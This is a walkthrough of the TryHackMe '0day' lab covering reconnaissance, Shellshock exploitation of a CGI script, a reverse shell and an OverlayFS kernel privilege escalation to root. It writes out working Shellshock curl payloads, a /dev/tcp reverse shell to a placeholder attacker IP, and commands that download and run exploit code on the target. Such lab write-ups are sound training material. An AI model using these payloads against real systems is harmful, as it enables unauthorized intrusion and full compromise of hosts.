# TryHackMe — 0day
A walkthrough of the **0day** room on TryHackMe, covering network reconnaissance, web server enumeration, exploitation of the Shellshock vulnerability (CVE-2014-6271), remote code execution, and Linux kernel privilege escalation to obtain root access.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses and credentials are lab-specific and should not be reused elsewhere.
## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | 0day |
| Difficulty | Easy |
| Operating System | Linux (Ubuntu) |
| Machine Type | Boot2Root |
| Primary Services | SSH, HTTP |
| Main Vulnerabilities | Shellshock (CVE-2014-6271), OverlayFS |
| Access | Remote Code Execution → Privilege Escalation |

### Scope

The assessment focuses on identifying and exploiting vulnerabilities in an outdated Linux environment. The attack surface includes web server enumeration, CGI functionality, remote command execution, and local privilege escalation.

### Objectives

- Perform network reconnaissance and service enumeration.
- Identify exposed web directories and application functionality.
- Exploit the Shellshock vulnerability to obtain initial access.
- Enumerate the compromised Linux environment.
- Exploit a local privilege escalation vulnerability to obtain root access.
- Retrieve the user and root flags.

### Skills & Tools

`Nmap` · `Gobuster` · `Nikto` · `Netcat` · `LinPEAS` · `GCC` · `Linux Exploitation`

## Overview

| Item | Details |
|---|---|
| Platform | TryHackMe |
| Room | 0day |
| Target OS | Ubuntu Linux (identified from service and kernel information) |
| Initial access | Shellshock — CVE-2014-6271 |
| Initial account | `www-data` |
| Privilege escalation | OverlayFS local privilege escalation — CVE-2015-1328 |
| Final access | `root` |

## Attack path

1. Scan the target and identify exposed services.
2. Enumerate web content and discover `/cgi-bin/test.cgi`.
3. Confirm remote command execution through the vulnerable CGI endpoint using Shellshock.
4. Catch a reverse shell as `www-data`.
5. Locate and read the user flag.
6. Run LinPEAS to enumerate local privilege-escalation opportunities.
7. Compile and execute the CVE-2015-1328 exploit to obtain root.
8. Read the root flag.

---

## 1. Reconnaissance

### Nmap

A full TCP port scan with service/version detection identified SSH on port `22` and Apache HTTP on port `80`.

```bash
nmap -p- -T4 -A <TARGET_IP>
```

**Observed services:**

| Port | Service | Version / Details |
|---:|---|---|
| 22/tcp | SSH | OpenSSH 6.6.1p1 Ubuntu |
| 80/tcp | HTTP | Apache httpd 2.4.7 (Ubuntu) |

![Nmap scan results](assets/01-nmap-scan.png)

### Web directory enumeration

Gobuster was used with the SecLists medium directory wordlist:

```bash
gobuster dir \
  -u http://<TARGET_IP>/ \
  -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
```

The scan discovered several paths, including `/cgi-bin/`, `/uploads/`, `/admin/`, `/backup/`, and `/secret/`. The CGI directory was particularly interesting because CGI scripts can be affected by Shellshock when running in a vulnerable Bash environment.

![Gobuster results](assets/02-gobuster-enumeration.png)

### Nikto

Nikto was used to inspect the web server and its exposed paths:

```bash
nikto -h http://<TARGET_IP>/
```

The scan reported the Apache version and highlighted `/cgi-bin/test.cgi` as an endpoint worth investigating.

![Nikto results](assets/03-nikto-scan.png)

---

## 2. Initial access — Shellshock (CVE-2014-6271)

Shellshock is a Bash vulnerability in which specially crafted environment-variable values can cause Bash to execute commands appended to a function definition. In this case, a crafted HTTP `User-Agent` header sent to a CGI script triggered command execution on the target.

The endpoint tested was:

```text
http://<TARGET_IP>/cgi-bin/test.cgi
```

### Confirm command execution

The following request used the `User-Agent` header to execute `whoami`:

```bash
curl -H 'User-Agent: () { :; }; echo; /bin/bash -c "whoami"' \
  http://<TARGET_IP>/cgi-bin/test.cgi
```

The response identified the web-server account, confirming remote command execution.

![Shellshock command execution](assets/04-shellshock-command-execution.png)

### Obtain a reverse shell

Start a Netcat listener on the attacking machine:

```bash
nc -nvlp 1234
```

![Netcat listener](assets/05-netcat-listener.png)

Then send a reverse-shell command through the vulnerable CGI endpoint. Replace `<ATTACKER_IP>` with the VPN/interface IP reachable from the target:

```bash
curl -H 'User-Agent: () { :; }; echo; /bin/bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/1234 0>&1"' \
  http://<TARGET_IP>/cgi-bin/test.cgi
```

![Shellshock reverse-shell request](assets/06-shellshock-reverse-shell-payload.png)

The listener received a connection and provided a shell running as `www-data`.

![Reverse shell as www-data](assets/07-reverse-shell-www-data.png)

*Note: the reverse shell is not fully interactive. The `no job control` message is expected for a basic Netcat shell.*

---

## 3. User flag

After obtaining the `www-data` shell, enumerate the home directories:

```bash
cd /home
ls -la
```

The `ryan` home directory contained `user.txt`. Read the file to retrieve the user flag:

```bash
cd /home/ryan
cat user.txt
```

![User flag location](assets/08-user-flag-location.png)

---

## 4. Privilege escalation enumeration

To identify possible local privilege-escalation paths, LinPEAS was transferred to the target and executed from `/tmp`.

On the attacking machine, host the script from a directory accessible over HTTP:

```bash
python3 -m http.server 80
```

From the target shell:

```bash
cd /tmp
wget http://<ATTACKER_IP>/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

LinPEAS reported system details, including an old Ubuntu kernel/build environment. The results suggested investigating known local privilege-escalation vulnerabilities applicable to the installed kernel.

![LinPEAS transfer and execution](assets/09-transfer-linpeas.png)

![LinPEAS findings](assets/10-linpeas-enumeration.png)

---

## 5. Root access — CVE-2015-1328

The machine was vulnerable to **CVE-2015-1328**, a local privilege-escalation vulnerability affecting the OverlayFS implementation in certain Ubuntu kernels. The proof of concept used in this walkthrough is available from [Exploit-DB, exploit 37292](https://www.exploit-db.com/exploits/37292).

> The exploit must only be used in the authorized lab. Kernel exploit applicability depends on the exact kernel build and system configuration; do not assume that every Ubuntu system is vulnerable.

### Transfer the proof of concept

Download the source code on the attacking machine and make it available through the temporary HTTP server. From the target:

```bash
cd /tmp
wget http://<ATTACKER_IP>/CVE-2015-1328.c
```

![Download the CVE-2015-1328 source](assets/11-download-local-privilege-escalation-exploit.png)

### Resolve the GCC compilation error

The first compilation attempt failed:

```bash
gcc CVE-2015-1328.c -o CVE-2015-1328
```

The error indicated that GCC could not execute `cc1`:

```text
gcc: error trying to exec 'cc1': execvp: No such file or directory
```

In this environment, the `PATH` value did not include the standard system binary directories in the expected order. Reset it and retry the compilation:

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
gcc CVE-2015-1328.c -o CVE-2015-1328
```

![Correct PATH and compile exploit](assets/12-fix-gcc-path-and-compile.png)

**Alternative:** compile the source on the attacking Linux machine using a compatible toolchain, then transfer the resulting binary to the target. Cross-compilation may be necessary if the target and attacking systems use different architectures or ABIs.

### Execute the exploit

Run the compiled proof of concept:

```bash
./CVE-2015-1328
```

The exploit completed and the session obtained root privileges. Verify the effective user:

```bash
whoami
```

Expected result:

```text
root
```

Then retrieve the root flag:

```bash
cat /root/root.txt
```

![Root shell and root flag](assets/13-root-access-and-root-flag.png)

---

## 6. Findings and lessons learned

| Finding | Security impact | Defensive recommendation |
|---|---|---|
| Shellshock in the CGI/Bash execution path (CVE-2014-6271) | Unauthenticated remote command execution through a crafted HTTP request | Patch Bash, remove or isolate legacy CGI where possible, and restrict exposed web functionality |
| Outdated web-server software | Older software can contain known vulnerabilities and may lack current security fixes | Maintain supported versions and a regular patch-management process |
| Local privilege escalation via OverlayFS (CVE-2015-1328) | A local low-privileged account can potentially escalate to root on affected kernels | Upgrade to a fixed, supported kernel and reboot into the patched kernel |
| Excessive exposure of legacy endpoints | CGI paths can increase the attack surface | Disable unused endpoints and apply least-privilege controls |

### Key takeaways

- Service enumeration and web content discovery helped identify the CGI endpoint.
- Nikto findings provided a useful lead, but the Shellshock behavior was confirmed with a controlled proof-of-concept request.
- A reverse shell converted the remote command-execution primitive into an interactive foothold.
- LinPEAS helped identify potential privilege-escalation avenues; findings still need to be validated against the target configuration.
- The local exploit initially failed to compile because of the target's `PATH` configuration. Correcting the environment allowed GCC to locate its compiler components.

## References

- [TryHackMe — 0day room](https://tryhackme.com/room/0day)
- [CVE-2014-6271 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2014-6271)
- [Shellshock technical overview — INE](https://ine.com/blog/shockin-shells-shellshock-cve-2014-6271)
- [CVE-2015-1328 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2015-1328)
- [Exploit-DB — CVE-2015-1328, exploit 37292](https://www.exploit-db.com/exploits/37292)
- [LinPEAS — PEASS-ng](https://github.com/peass-ng/PEASS-ng)

---

*Write-up prepared from my lab notes and screenshots. Target addresses and attacker VPN addresses shown in the original terminal captures are specific to that lab session; replace them with your own values when reproducing the steps.*
